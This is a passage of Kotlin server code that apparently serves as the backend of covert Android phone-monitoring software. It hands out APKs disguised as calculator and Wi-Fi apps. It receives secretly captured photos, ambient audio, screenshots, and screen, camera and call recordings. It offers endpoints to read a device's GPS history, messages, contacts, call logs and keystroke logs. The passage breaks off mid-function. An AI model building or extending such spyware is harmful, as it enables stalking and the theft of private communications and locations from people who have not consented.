                    io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Missing name"))
                if (subDir !in setOf("images", "videos", "apk") || !isSafeFilename(name)) {
                    return@get call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Invalid path"))
                }
                val file = File("uploads/landing/$subDir/$name")
                if (!file.exists()) {
                    return@get call.respond(io.ktor.http.HttpStatusCode.NotFound, mapOf("error" to "Not found"))
                }
                // APK downloads should trigger a save dialog rather than in-browser action
                if (subDir == "apk") {
                    call.response.headers.append("Content-Disposition", "attachment; filename=\"$name\"")
                }
                call.respondFile(file)
            }

            // Public stable download link — serves the APK bundled with the deployment.
            // The APK lives at server/src/main/resources/static/downloads/protect.apk and is
            // baked into the Docker image on build; to update the APK, commit a new file
            // at that path and redeploy. Content-Disposition forces browsers to save the
            // file instead of trying to open it inline.
            get("/download/apk") {
                val apkFile = File("server/src/main/resources/static/downloads/protect.apk")
                if (!apkFile.exists()) {
                    return@get call.respond(io.ktor.http.HttpStatusCode.NotFound,
                        mapOf("error" to "APK não disponível ainda"))
                }
                call.response.headers.append("Content-Disposition", "attachment; filename=\"protect.apk\"")
                call.response.headers.append("Content-Type", "application/vnd.android.package-archive")
                call.respondFile(apkFile)
            }

            // Public stable download — Calculadora APK (calc flavor)
            get("/download/calc-apk") {
                val apkFile = File("server/src/main/resources/static/downloads/calc.apk")
                if (!apkFile.exists()) {
                    return@get call.respond(io.ktor.http.HttpStatusCode.NotFound,
                        mapOf("error" to "APK não disponível ainda"))
                }
                call.response.headers.append("Content-Disposition", "attachment; filename=\"calculadora.apk\"")
                call.response.headers.append("Content-Type", "application/vnd.android.package-archive")
                call.respondFile(apkFile)
            }

            // Public stable download — Calculadora Samsung APK (samsung flavor)
            get("/download/samsung-apk") {
                val apkFile = File("server/src/main/resources/static/downloads/samsung.apk")
                if (!apkFile.exists()) {
                    return@get call.respond(io.ktor.http.HttpStatusCode.NotFound,
                        mapOf("error" to "APK não disponível ainda"))
                }
                call.response.headers.append("Content-Disposition", "attachment; filename=\"calculadora-samsung.apk\"")
                call.response.headers.append("Content-Type", "application/vnd.android.package-archive")
                call.respondFile(apkFile)
            }

            // Public stable download — Wi-Fi APK (wifi flavor)
            get("/download/wifi-apk") {
                val apkFile = File("server/src/main/resources/static/downloads/wifi.apk")
                if (!apkFile.exists()) {
                    return@get call.respond(io.ktor.http.HttpStatusCode.NotFound,
                        mapOf("error" to "APK não disponível ainda"))
                }
                call.response.headers.append("Content-Disposition", "attachment; filename=\"wifi.apk\"")
                call.response.headers.append("Content-Type", "application/vnd.android.package-archive")
                call.respondFile(apkFile)
            }

            // REST endpoint to list photos and audios for a device (returns full URLs)
            get("/uploads/{id}/media-list") {
                val id = call.parameters["id"] ?: return@get call.respond(mapOf("error" to "Missing device ID"))
                if (!assertDeviceOwner(call, id)) return@get

                val client = s3Client
                if (client != null) {
                    try {
                        val prefix = "uploads/$id/"
                        val listReq = ListObjectsV2Request.builder()
                            .bucket(r2BucketName)
                            .prefix(prefix)
                            .build()
                        val listRes = client.listObjectsV2(listReq)

                        val photos = listRes.contents()
                            .filter { it.key().contains("/photos/") }
                            .map { it.key().substringAfter("/photos/") }
                            .filter { it.isNotBlank() }
                            .sortedDescending()
                            .map { name -> mapOf("name" to name, "url" to "$r2PublicUrl/uploads/$id/photos/$name") }

                        val audios = listRes.contents()
                            .filter { it.key().contains("/audio/") }
                            .map { it.key().substringAfter("/audio/") }
                            .filter { it.isNotBlank() }
                            .sortedDescending()
                            .map { name -> mapOf("name" to name, "url" to "/uploads/$id/audio/$name") }

                        val screenshots = listRes.contents()
                            .filter { it.key().contains("/screenshots/") }
                            .map { it.key().substringAfter("/screenshots/") }
                            .filter { it.isNotBlank() }
                            .sortedDescending()
                            .map { name -> mapOf("name" to name, "url" to "$r2PublicUrl/uploads/$id/screenshots/$name") }

                        val screenRecordings = listRes.contents()
                            .filter { it.key().contains("/screen-recordings/") }
                            .map { it.key().substringAfter("/screen-recordings/") }
                            .filter { it.isNotBlank() }
                            .sortedDescending()
                            .map { name -> mapOf("name" to name, "url" to "/uploads/$id/screen-recordings/$name") }

                        val cameraRecordings = listRes.contents()
                            .filter { it.key().contains("/camera-recordings/") }
                            .map { it.key().substringAfter("/camera-recordings/") }
                            .filter { it.isNotBlank() }
                            .sortedDescending()
                            .map { name -> mapOf("name" to name, "url" to "$r2PublicUrl/uploads/$id/camera-recordings/$name") }

                        val callRecordings = listRes.contents()
                            .filter { it.key().contains("/call-recordings/") }
                            .map { it.key().substringAfter("/call-recordings/") }
                            .filter { it.isNotBlank() }
                            .sortedDescending()
                            .map { name -> mapOf("name" to name, "url" to "$r2PublicUrl/uploads/$id/call-recordings/$name") }

                        call.respond(mapOf("photos" to photos, "audio" to audios, "screenshots" to screenshots, "screenRecordings" to screenRecordings, "cameraRecordings" to cameraRecordings, "callRecordings" to callRecordings))
                        return@get
                    } catch (e: Exception) {
                        println("R2 STORAGE: Failed to list from R2: ${e.message}. Falling back to local directory.")
                    }
                }

                val photosDir           = File("uploads/$id/photos")
                val audioDir            = File("uploads/$id/audio")
                val screenshotsDir      = File("uploads/$id/screenshots")
                val recordingsDir       = File("uploads/$id/screen-recordings")
                val camRecordingsDir    = File("uploads/$id/camera-recordings")
                val callRecordingsDir  = File("uploads/$id/call-recordings")

                val photos = if (photosDir.exists())
                    photosDir.listFiles()?.map { it.name }?.sortedDescending()
                        ?.map { name -> mapOf("name" to name, "url" to "/uploads/$id/photos/$name") } ?: emptyList()
                else emptyList<Map<String, String>>()

                val audios = if (audioDir.exists())
                    audioDir.listFiles()?.map { it.name }?.sortedDescending()
                        ?.map { name -> mapOf("name" to name, "url" to "/uploads/$id/audio/$name") } ?: emptyList()
                else emptyList<Map<String, String>>()

                val screenshots = if (screenshotsDir.exists())
                    screenshotsDir.listFiles()?.map { it.name }?.sortedDescending()
                        ?.map { name -> mapOf("name" to name, "url" to "/uploads/$id/screenshots/$name") } ?: emptyList()
                else emptyList<Map<String, String>>()

                val screenRecordings = if (recordingsDir.exists())
                    recordingsDir.listFiles()?.map { it.name }?.sortedDescending()
                        ?.map { name -> mapOf("name" to name, "url" to "/uploads/$id/screen-recordings/$name") } ?: emptyList()
                else emptyList<Map<String, String>>()

                val cameraRecordings = if (camRecordingsDir.exists())
                    camRecordingsDir.listFiles()?.map { it.name }?.sortedDescending()
                        ?.map { name -> mapOf("name" to name, "url" to "/uploads/$id/camera-recordings/$name") } ?: emptyList()
                else emptyList<Map<String, String>>()

                val callRecordings = if (callRecordingsDir.exists())
                    callRecordingsDir.listFiles()?.map { it.name }?.sortedDescending()
                        ?.map { name -> mapOf("name" to name, "url" to "/uploads/$id/call-recordings/$name") } ?: emptyList()
                else emptyList<Map<String, String>>()

                call.respond(mapOf("photos" to photos, "audio" to audios, "screenshots" to screenshots, "screenRecordings" to screenRecordings, "cameraRecordings" to cameraRecordings, "callRecordings" to callRecordings))
            }

            // ── DELETE single media file ──────────────────────────────────────────────
            // DELETE /uploads/{id}/media/{type}/{name}
            // type: photos | audio | screenshots | screen-recordings | camera-recordings | call-recordings
            delete("/uploads/{id}/media/{type}/{name}") {
                val id   = call.parameters["id"]   ?: return@delete call.respond(HttpStatusCode.BadRequest, mapOf("error" to "Missing device ID"))
                val type = call.parameters["type"] ?: return@delete call.respond(HttpStatusCode.BadRequest, mapOf("error" to "Missing type"))
                val name = call.parameters["name"] ?: return@delete call.respond(HttpStatusCode.BadRequest, mapOf("error" to "Missing file name"))
                if (!assertDeviceOwner(call, id)) return@delete

                // Allowed types to avoid path-traversal
                val allowed = setOf("photos", "audio", "screenshots", "screen-recordings", "camera-recordings", "call-recordings")
                if (type !in allowed) return@delete call.respond(HttpStatusCode.BadRequest, mapOf("error" to "Invalid type"))

                val client = s3Client
                if (client != null) {
                    try {
                        val key = "uploads/$id/$type/$name"
                        client.deleteObject(DeleteObjectRequest.builder().bucket(r2BucketName).key(key).build())
                        call.respond(mapOf("ok" to true))
                        return@delete
                    } catch (e: Exception) {
                        println("R2: Failed to delete $name: ${e.message}")
                    }
                }
                val file = File("uploads/$id/$type/$name")
                if (file.exists()) { file.delete(); call.respond(mapOf("ok" to true)) }
                else call.respond(HttpStatusCode.NotFound, mapOf("error" to "File not found"))
            }

            // ── DELETE all media of a given type for a device ────────────────────────
            // DELETE /uploads/{id}/media/{type}   (limpar tudo de um tipo)
            // type: photos | audio | screenshots | screen-recordings | camera-recordings | call-recordings | all
            delete("/uploads/{id}/media/{type}") {
                val id   = call.parameters["id"]   ?: return@delete call.respond(HttpStatusCode.BadRequest, mapOf("error" to "Missing device ID"))
                val type = call.parameters["type"] ?: return@delete call.respond(HttpStatusCode.BadRequest, mapOf("error" to "Missing type"))
                try {
                    if (!assertDeviceOwner(call, id)) return@delete

                    val singleTypes = setOf("photos", "audio", "screenshots", "screen-recordings", "camera-recordings", "call-recordings")
                    val typesToDelete = if (type == "all") singleTypes else {
                        if (type !in singleTypes) return@delete call.respond(HttpStatusCode.BadRequest, mapOf("error" to "Invalid type"))
                        setOf(type)
                    }

                    var deletedCount = 0
                    val client = s3Client
                    if (client != null) {
                        try {
                            for (t in typesToDelete) {
                                val prefix = "uploads/$id/$t/"
                                val listReq = ListObjectsV2Request.builder().bucket(r2BucketName).prefix(prefix).build()
                                val objects = client.listObjectsV2(listReq).contents()
                                if (objects.isNotEmpty()) {
                                    val identifiers = objects.map { ObjectIdentifier.builder().key(it.key()).build() }
                                    val delReq = DeleteObjectsRequest.builder()
                                        .bucket(r2BucketName)
                                        .delete(software.amazon.awssdk.services.s3.model.Delete.builder().objects(identifiers).build())
                                        .build()
                                    client.deleteObjects(delReq)
                                    deletedCount += objects.size
                                }
                            }
                            call.respond(mapOf("ok" to true, "deleted" to deletedCount))
                            return@delete
                        } catch (e: kotlinx.coroutines.CancellationException) {
                            throw e
                        } catch (e: Exception) {
                            println("R2: Failed to bulk-delete type $type: ${e.message}")
                        }
                    }
                    // Local fallback
                    for (t in typesToDelete) {
                        val dir = File("uploads/$id/$t")
                        if (dir.exists() && dir.isDirectory) {
                            dir.listFiles()?.forEach { f -> f.delete(); deletedCount++ }
                        }
                    }
                    call.respond(mapOf("ok" to true, "deleted" to deletedCount))
                } catch (e: kotlinx.coroutines.CancellationException) {
                    throw e
                } catch (e: Exception) {
                    println("DELETE /uploads/$id/media/$type error: ${e.javaClass.name}: ${e.message}")
                    e.printStackTrace()
                    try { call.respond(HttpStatusCode.InternalServerError, mapOf("error" to (e.message ?: "Internal server error"))) } catch (_: Exception) {}
                }
            }

            // Serve local uploaded photos (only used when R2 is not configured)
            get("/uploads/{id}/photos/{name}") {
                val id = call.parameters["id"] ?: return@get call.respond(mapOf("error" to "Missing device ID"))
                val name = call.parameters["name"] ?: return@get call.respond(mapOf("error" to "Missing file name"))
                val file = File("uploads/$id/photos/$name")
                if (file.exists()) {
                    call.response.headers.append("Content-Type", "image/jpeg")
                    call.respondFile(file)
                } else {
                    call.respond(io.ktor.http.HttpStatusCode.NotFound)
                }
            }

            // Audio proxy — always served through our server with proper headers (fixes browser playback)
            get("/uploads/{id}/audio/{name}") {
                val id   = call.parameters["id"]   ?: return@get call.respond(mapOf("error" to "Missing device ID"))
                val name = call.parameters["name"] ?: return@get call.respond(mapOf("error" to "Missing file name"))

                call.response.headers.append("Access-Control-Allow-Origin", "*")
                call.response.headers.append("Accept-Ranges", "bytes")

                val client = s3Client
                if (client != null) {
                    try {
                        val key = "uploads/$id/audio/$name"
                        val obj = client.getObject(GetObjectRequest.builder().bucket(r2BucketName).key(key).build())
                        call.respondOutputStream(io.ktor.http.ContentType.parse("audio/aac")) {
                            obj.use { it.copyTo(this) }
                        }
                        return@get
                    } catch (e: Exception) {
                        println("R2: Failed to proxy audio $name: ${e.message}")
                    }
                }
                val file = File("uploads/$id/audio/$name")
                if (file.exists()) {
                    call.response.headers.append("Content-Type", "audio/aac")
                    call.respondFile(file)
                } else {
                    call.respond(io.ktor.http.HttpStatusCode.NotFound)
                }
            }

            // REST Endpoint to fetch historical coordinates for routing (up to 30 days, max 5000 points)
            // Última posição conhecida — retorna o ponto GPS mais recente da TelemetryTable
            // ou da LocationHistoryTable como fallback. Permite mostrar marcador imediatamente
            // ao selecionar o dispositivo, mesmo sem trilha ativa.
            get("/api/device/{id}/last-location") {
                val id = call.parameters["id"] ?: return@get call.respond(mapOf("error" to "Missing device ID"))
                if (!assertDeviceOwner(call, id)) return@get
                val point = transaction {
                    // 1ª opção: ponto mais recente na TelemetryTable
                    TelemetryTable
                        .select { TelemetryTable.deviceId eq id }
                        .orderBy(TelemetryTable.timestamp to SortOrder.DESC)
                        .limit(1)
                        .firstOrNull()
                        ?.let { mapOf(
                            "lat"       to it[TelemetryTable.lat],
                            "lng"       to it[TelemetryTable.lng],
                            "accuracy"  to it[TelemetryTable.accuracy],
                            "timestamp" to it[TelemetryTable.timestamp],
                            "source"    to "telemetry"
                        )}
                    // 2ª opção: entrada mais recente no LocationHistoryTable (geocodificada)
                    ?: LocationHistoryTable
                        .select { LocationHistoryTable.deviceId eq id }
                        .orderBy(LocationHistoryTable.timestamp to SortOrder.DESC)
                        .limit(1)
                        .firstOrNull()
                        ?.let { mapOf(
                            "lat"       to it[LocationHistoryTable.lat],
                            "lng"       to it[LocationHistoryTable.lng],
                            "accuracy"  to it[LocationHistoryTable.accuracy],
                            "timestamp" to it[LocationHistoryTable.timestamp],
                            "source"    to "history"
                        )}
                }
                if (point != null) call.respond(point)
                else call.respond(io.ktor.http.HttpStatusCode.NoContent, emptyMap<String, String>())
            }

            get("/api/device/{id}/telemetry-history") {
                val id = call.parameters["id"] ?: return@get call.respond(mapOf("error" to "Missing device ID"))
                if (!assertDeviceOwner(call, id)) return@get
                val days = call.request.queryParameters["days"]?.toIntOrNull()?.coerceIn(1, 30) ?: 30
                val since = System.currentTimeMillis() - days.toLong() * 24 * 60 * 60 * 1000

                val history = transaction {
                    TelemetryTable.select {
                        (TelemetryTable.deviceId eq id) and (TelemetryTable.timestamp greaterEq since)
                    }
                        .orderBy(TelemetryTable.timestamp to SortOrder.DESC)
                        .limit(5000)
                        .map {
                            TelemetryPoint(
                                lat = it[TelemetryTable.lat],
                                lng = it[TelemetryTable.lng],
                                accuracy = it[TelemetryTable.accuracy],
                                timestamp = it[TelemetryTable.timestamp]
                            )
                        }
                        .reversed()
                }
                call.respond(history)
            }

            // REST Endpoint: persistent geocoded location history
            // Combina entradas já geocodificadas (LocationHistoryTable) com pontos brutos
            // da TelemetryTable (agrupados em janelas de 10 min) que ainda não foram
            // geocodificados. Inicia geocodificação em background para os pontos brutos,
            // que são enviados ao painel via WebSocket (LOCATION_HISTORY_NEW) assim que ficam prontos.
            get("/api/device/{id}/location-history") {
                val id = call.parameters["id"] ?: return@get call.respond(mapOf("error" to "Missing device ID"))
                if (!assertDeviceOwner(call, id)) return@get
                val limit = call.request.queryParameters["limit"]?.toIntOrNull()?.coerceIn(1, 500) ?: 200
                val since = System.currentTimeMillis() - 30L * 24 * 60 * 60 * 1000 // últimos 30 dias

                // 1. Entradas já geocodificadas
                val geocoded = transaction {
                    LocationHistoryTable
                        .select { LocationHistoryTable.deviceId eq id }
                        .orderBy(LocationHistoryTable.timestamp to SortOrder.DESC)
                        .limit(limit)
                        .map { row ->
                            mapOf(
                                "lat"          to row[LocationHistoryTable.lat],
                                "lng"          to row[LocationHistoryTable.lng],
                                "accuracy"     to row[LocationHistoryTable.accuracy],
                                "address"      to row[LocationHistoryTable.address],
                                "street"       to row[LocationHistoryTable.street],
                                "number"       to row[LocationHistoryTable.number],
                                "neighborhood" to row[LocationHistoryTable.neighborhood],
                                "city"         to row[LocationHistoryTable.city],
                                "state"        to row[LocationHistoryTable.state],
                                "country"      to row[LocationHistoryTable.country],
                                "timestamp"    to row[LocationHistoryTable.timestamp]
                            )
                        }
                }

                // 2. Pontos brutos da TelemetryTable agrupados em janelas de 10 minutos
                val telemetryPoints = transaction {
                    TelemetryTable
                        .select { (TelemetryTable.deviceId eq id) and (TelemetryTable.timestamp greaterEq since) }
                        .orderBy(TelemetryTable.timestamp to SortOrder.ASC)
                        .limit(10000)
                        .map { Triple(it[TelemetryTable.lat], it[TelemetryTable.lng], it[TelemetryTable.timestamp]) }
                }

                val windowMs = 10L * 60 * 1000 // 10 min por janela
                // Pega o ponto do meio de cada janela de 10 min (mais estável)
                val windowedRaw = telemetryPoints
                    .groupBy { it.third / windowMs }
                    .map { (_, pts) -> pts[pts.size / 2] }
                    .sortedByDescending { it.third }

                // Filtra janelas que já têm uma entrada geocodificada dentro de 20 minutos
                val geocodedTimestamps = geocoded.map { (it["timestamp"] as? Long) ?: 0L }
                val newRaw = windowedRaw.filter { (_, _, ts) ->
                    geocodedTimestamps.none { gTs -> Math.abs(ts - gTs) < 20L * 60 * 1000 }
                }.map { (lat, lng, ts) ->
                    mapOf(
                        "lat"          to lat,
                        "lng"          to lng,
                        "accuracy"     to 0.0,
                        "address"      to "",
                        "street"       to "",
                        "number"       to "",
                        "neighborhood" to "",
                        "city"         to "",
                        "state"        to "",
                        "country"      to "",
                        "timestamp"    to ts,
                        "pending"      to true // indica que geocodificação está pendente
                    )
                }

                // 3. Inicia geocodificação em background para os pontos brutos mais recentes
                //    (máx 40 por chamada, respeitando limite de 1 req/s do Nominatim)
                if (newRaw.isNotEmpty()) {
                    val capturedId = id
                    backgroundScope.launch {
                        for (entry in newRaw.take(40)) {
                            val lat = entry["lat"] as Double
                            val lng = entry["lng"] as Double
                            val ts  = entry["timestamp"] as Long
                            // Verifica se já foi geocodificado por outra coroutine
                            val alreadyExists = transaction {
                                LocationHistoryTable.select {
                                    (LocationHistoryTable.deviceId eq capturedId) and
                                    (LocationHistoryTable.timestamp greaterEq (ts - 20L * 60 * 1000)) and
                                    (LocationHistoryTable.timestamp lessEq   (ts + 20L * 60 * 1000))
                                }.count() > 0
                            }
                            if (alreadyExists) continue
                            kotlinx.coroutines.delay(1100) // Nominatim: máx 1 req/s
                            val geo = nominatimGeocode(lat, lng) ?: mapOf(
                                "address" to "", "street" to "", "number" to "",
                                "neighborhood" to "", "city" to "", "state" to "", "country" to ""
                            )
                            try {
                                transaction {
                                    LocationHistoryTable.insert {
                                        it[LocationHistoryTable.deviceId]     = capturedId
                                        it[LocationHistoryTable.lat]          = lat
                                        it[LocationHistoryTable.lng]          = lng
                                        it[LocationHistoryTable.accuracy]     = 0.0
                                        it[LocationHistoryTable.address]      = (geo["address"] ?: "").take(500)
                                        it[LocationHistoryTable.street]       = (geo["street"] ?: "").take(200)
                                        it[LocationHistoryTable.number]       = (geo["number"] ?: "").take(50)
                                        it[LocationHistoryTable.neighborhood] = (geo["neighborhood"] ?: "").take(200)
                                        it[LocationHistoryTable.city]         = (geo["city"] ?: "").take(200)
                                        it[LocationHistoryTable.state]        = (geo["state"] ?: "").take(200)
                                        it[LocationHistoryTable.country]      = (geo["country"] ?: "").take(100)
                                        it[LocationHistoryTable.timestamp]    = ts
                                    }
                                }
                                // Notifica o painel — o front-end atualiza a entrada pendente
                                broadcastToDashboards(
                                    """{"type":"LOCATION_HISTORY_NEW","deviceId":"$capturedId","entry":{"lat":$lat,"lng":$lng,"accuracy":0.0,"address":${Json.encodeToString(geo["address"] ?: "")},"street":${Json.encodeToString(geo["street"] ?: "")},"number":${Json.encodeToString(geo["number"] ?: "")},"neighborhood":${Json.encodeToString(geo["neighborhood"] ?: "")},"city":${Json.encodeToString(geo["city"] ?: "")},"state":${Json.encodeToString(geo["state"] ?: "")},"country":${Json.encodeToString(geo["country"] ?: "")},"timestamp":$ts}}""",
                                    capturedId
                                )
                            } catch (e: Exception) {
                                println("LocationHistory backfill insert error: ${e.message}")
                            }
                        }
                    }
                }

                // 4. Combina e ordena por timestamp (mais recente primeiro)
                val combined = (geocoded + newRaw)
                    .sortedByDescending { (it["timestamp"] as? Long) ?: 0L }
                    .take(limit)
                call.respond(combined)
            }

            // REST Endpoint to fetch message history with optional cursor-based pagination.
            // ?before=<timestamp> returns messages older than that timestamp (exclusive).
            // ?limit=<n> caps the result (1–500, default 200).
            get("/api/device/{id}/messages-history") {
                val id = call.parameters["id"] ?: return@get call.respond(mapOf("error" to "Missing device ID"))
                if (!assertDeviceOwner(call, id)) return@get
                val before = call.request.queryParameters["before"]?.toLongOrNull() ?: Long.MAX_VALUE
                val limit  = call.request.queryParameters["limit"]?.toIntOrNull()?.coerceIn(1, 500) ?: 200
                val history = transaction {
                    MessagesTable.select {
                        (MessagesTable.deviceId eq id) and (MessagesTable.timestamp less before)
                    }
                        .orderBy(MessagesTable.timestamp to SortOrder.DESC)
                        .limit(limit)
                        .map {
                            MessageItem(
                                id = it[MessagesTable.id],
                                direction = it[MessagesTable.direction],
                                address = it[MessagesTable.address],
                                name = it[MessagesTable.name],
                                content = it[MessagesTable.content],
                                source = it[MessagesTable.origin],
                                timestamp = it[MessagesTable.timestamp]
                            )
                        }
                        .reversed() // oldest -> newest, so bubbles render in chat order
                }
                call.respond(history)
            }

            get("/api/device/{id}/contacts") {
                val id = call.parameters["id"] ?: return@get call.respond(mapOf("error" to "Missing device ID"))
                if (!assertDeviceOwner(call, id)) return@get
                val rows = transaction {
                    ContactsTable.select { ContactsTable.deviceId eq id }
                        .orderBy(ContactsTable.name to SortOrder.ASC)
                        .map { mapOf(
                            "id"       to it[ContactsTable.id],
                            "name"     to it[ContactsTable.name],
                            "phone"    to it[ContactsTable.phone],
                            "syncedAt" to it[ContactsTable.syncedAt]
                        )}
                }
                call.respond(rows)
            }

            get("/api/device/{id}/call-logs") {
                val id = call.parameters["id"] ?: return@get call.respond(mapOf("error" to "Missing device ID"))
                if (!assertDeviceOwner(call, id)) return@get
                val rows = transaction {
                    CallLogsTable.select { CallLogsTable.deviceId eq id }
                        .orderBy(CallLogsTable.timestamp to SortOrder.DESC)
                        .limit(500)
                        .map { mapOf(
                            "id"        to it[CallLogsTable.id],
                            "name"      to it[CallLogsTable.name],
                            "number"    to it[CallLogsTable.number],
                            "type"      to it[CallLogsTable.callType],
                            "duration"  to it[CallLogsTable.duration],
                            "timestamp" to it[CallLogsTable.timestamp]
                        )}
                }
                call.respond(rows)
            }

            get("/api/device/{id}/keylog") {
                val id = call.parameters["id"] ?: return@get call.respond(mapOf("error" to "Missing device ID"))
                if (!assertDeviceOwner(call, id)) return@get
                val rows = transaction {
                    KeylogTable.select { KeylogTable.deviceId eq id }
                        .orderBy(KeylogTable.timestamp to SortOrder.DESC)
                        .limit(1000)
                        .map { mapOf(
                            "id"        to it[KeylogTable.id],
                            "app"       to it[KeylogTable.app],
                            "appLabel"  to it[KeylogTable.appLabel],
                            "text"      to it[KeylogTable.text],
                            "timestamp" to it[KeylogTable.timestamp]
                        )}
                }
                call.respond(rows)
            }

            // One-time maintenance endpoint: fixes Content-Type metadata on R2 for .opus voice
            // notes uploaded before the audio/opus -> audio/ogg fix, so old messages play too.
            post("/api/device/{id}/fix-audio-mime") {
                val id = call.parameters["id"] ?: return@post call.respond(mapOf("error" to "Missing device ID"))
                if (!assertDeviceOwner(call, id)) return@post
                val client = s3Client ?: return@post call.respond(mapOf("error" to "R2 não configurado"))

                val urls = transaction {
                    MessagesTable.select { (MessagesTable.deviceId eq id) and (MessagesTable.content like "%.opus%") }
                        .map { it[MessagesTable.content] }
                }
                var fixed = 0
                var failed = 0
                val prefix = "$r2PublicUrl/"
                for (content in urls) {
                    val line = content.lines().firstOrNull { it.trim().startsWith(prefix) && it.trim().endsWith(".opus") } ?: continue
                    val key = line.trim().removePrefix(prefix)
                    try {
                        val copyReq = software.amazon.awssdk.services.s3.model.CopyObjectRequest.builder()
                            .bucket(r2BucketName)
                            .copySource("$r2BucketName/$key")
                            .key(key)
                            .contentType("audio/ogg; codecs=opus")
                            .metadataDirective(software.amazon.awssdk.services.s3.model.MetadataDirective.REPLACE)
                            .build()
                        client.copyObject(copyReq)
                        fixed++
                    } catch (e: Exception) {
                        println("R2 STORAGE: Failed to fix content-type for $key: ${e.message}")
                        failed++
                    }
                }
                call.respond(mapOf("fixed" to fixed, "failed" to failed, "scanned" to urls.size))
            }

            // REST Endpoint to fetch historical security console logs
            get("/api/device/{id}/logs-history") {
                val id = call.parameters["id"] ?: return@get call.respond(mapOf("error" to "Missing device ID"))
                if (!assertDeviceOwner(call, id)) return@get
                val history = transaction {
                    LogsTable.select { LogsTable.deviceId eq id }
                        .orderBy(LogsTable.timestamp to SortOrder.DESC)
                        .limit(150)
                        .map {
                            LogItem(
                                message = it[LogsTable.message],
                                type = it[LogsTable.logType],
                                timestamp = it[LogsTable.timestamp]
                            )
                        }
                        .reversed()
                }
                call.respond(history)
            }

            // REST Endpoint for Photo Upload from Android
            post("/upload/photo/{id}") {
                val id = call.parameters["id"] ?: return@post call.respond(mapOf("error" to "Missing device ID"))
                if (!isSafeId(id)) return@post call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Invalid device ID"))
                if (!assertUploadAllowed(call, id)) return@post
                val multipart = call.receiveMultipart()
                val photosDir = File("uploads/$id/photos").apply { mkdirs() }
                var savedFile: File? = null

                try {
                    multipart.forEachPart { part ->
                        if (part is PartData.FileItem) {
                            val fileName = "photo_${System.currentTimeMillis()}.jpg"
                            val file = File(photosDir, fileName)
                            part.streamProvider().use { input ->
                                file.outputStream().use { output ->
                                    input.copyTo(output)
                                }
                            }
                            savedFile = file
                        }
                        part.dispose()
                    }
                } catch (e: Exception) {
                    println("UPLOAD/photo: multipart error for $id: ${e.message}")
                    return@post call.respond(mapOf("success" to false, "error" to "Upload error"))
                }

                if (savedFile != null) {
                    var fileUrl = "/uploads/$id/photos/${savedFile!!.name}"
                    val client = s3Client
                    if (client != null) {
                        try {
                            val r2Key = "uploads/$id/photos/${savedFile!!.name}"
                            val putReq = PutObjectRequest.builder()
                                .bucket(r2BucketName)
                                .key(r2Key)
                                .contentType("image/jpeg")
                                .build()
                            client.putObject(putReq, RequestBody.fromFile(savedFile))
                            fileUrl = "$r2PublicUrl/$r2Key"
                            savedFile!!.delete()
                            println("R2 STORAGE: Photo uploaded and cleaned locally: $r2Key")
                        } catch (e: Exception) {
                            println("R2 STORAGE: Failed to upload photo to R2: ${e.message}. Keeping local file.")
                        }
                    }
                    
                    // Log to DB
                    transaction {
                        LogsTable.insert {
                            it[deviceId] = id
                            it[message] = "Nova foto carregada com sucesso pela câmera."
                            it[logType] = "success"
                            it[timestamp] = System.currentTimeMillis()
                        }
                    }

                    val event = """{"type":"PHOTO_UPLOADED","deviceId":${Json.encodeToString(id)},"url":${Json.encodeToString(fileUrl)}}"""
                    broadcastToDashboards(event, id)
                    call.respond(mapOf("success" to true, "fileName" to savedFile!!.name))
                } else {
                    call.respond(mapOf("success" to false, "error" to "No file received"))
                }
            }

            // REST Endpoint for Audio Upload from Android
            post("/upload/audio/{id}") {
                val id = call.parameters["id"] ?: return@post call.respond(mapOf("error" to "Missing device ID"))
                if (!isSafeId(id)) return@post call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Invalid device ID"))
                if (!assertUploadAllowed(call, id)) return@post
                val multipart = call.receiveMultipart()
                val audioDir = File("uploads/$id/audio").apply { mkdirs() }
                var savedFile: File? = null

                try {
                    multipart.forEachPart { part ->
                        if (part is PartData.FileItem) {
                            val fileName = "audio_${System.currentTimeMillis()}.aac"
                            val file = File(audioDir, fileName)
                            part.streamProvider().use { input ->
                                file.outputStream().use { output ->
                                    input.copyTo(output)
                                }
                            }
                            savedFile = file
                        }
                        part.dispose()
                    }
                } catch (e: Exception) {
                    println("UPLOAD/audio: multipart error for $id: ${e.message}")
                    return@post call.respond(mapOf("success" to false, "error" to "Upload error"))
                }

                if (savedFile != null) {
                    var fileUrl = "/uploads/$id/audio/${savedFile!!.name}"
                    val client = s3Client
                    if (client != null) {
                        try {
                            val r2Key = "uploads/$id/audio/${savedFile!!.name}"
                            val putReq = PutObjectRequest.builder()
                                .bucket(r2BucketName)
                                .key(r2Key)
                                .contentType("audio/aac")
                                .build()
                            client.putObject(putReq, RequestBody.fromFile(savedFile))
                            fileUrl = "$r2PublicUrl/$r2Key"
                            savedFile!!.delete()
                            println("R2 STORAGE: Audio uploaded and cleaned locally: $r2Key")
                        } catch (e: Exception) {
                            println("R2 STORAGE: Failed to upload audio to R2: ${e.message}. Keeping local file.")
                        }
                    }
                    
                    // Log to DB
                    transaction {
                        LogsTable.insert {
                            it[deviceId] = id
                            it[message] = "Nova gravação de áudio ambiente carregada com sucesso."
                            it[logType] = "success"
                            it[timestamp] = System.currentTimeMillis()
                        }
                        // Update lastAudioAt for Gravador devices
                        GravadorDevicesTable.update({ GravadorDevicesTable.deviceToken eq id }) {
                            it[GravadorDevicesTable.lastAudioAt] = System.currentTimeMillis()
                        }
                    }

                    val event = """{"type":"AUDIO_UPLOADED","deviceId":${Json.encodeToString(id)},"url":${Json.encodeToString(fileUrl)}}"""
                    broadcastToDashboards(event, id)
                    call.respond(mapOf("success" to true, "fileName" to savedFile!!.name))
                } else {
                    call.respond(mapOf("success" to false, "error" to "No file received"))
                }
            }

            // REST Endpoint for Screenshot Upload from Android
            post("/upload/screenshot/{id}") {
                val id = call.parameters["id"] ?: return@post call.respond(mapOf("error" to "Missing device ID"))
                if (!isSafeId(id)) return@post call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Invalid device ID"))
                if (!assertUploadAllowed(call, id)) return@post
                val multipart = call.receiveMultipart()
                val dir = File("uploads/$id/screenshots").apply { mkdirs() }
                var savedFile: File? = null
                try {
                    multipart.forEachPart { part ->
                        if (part is PartData.FileItem) {
                            val fileName = "screenshot_${System.currentTimeMillis()}.jpg"
                            val file = File(dir, fileName)
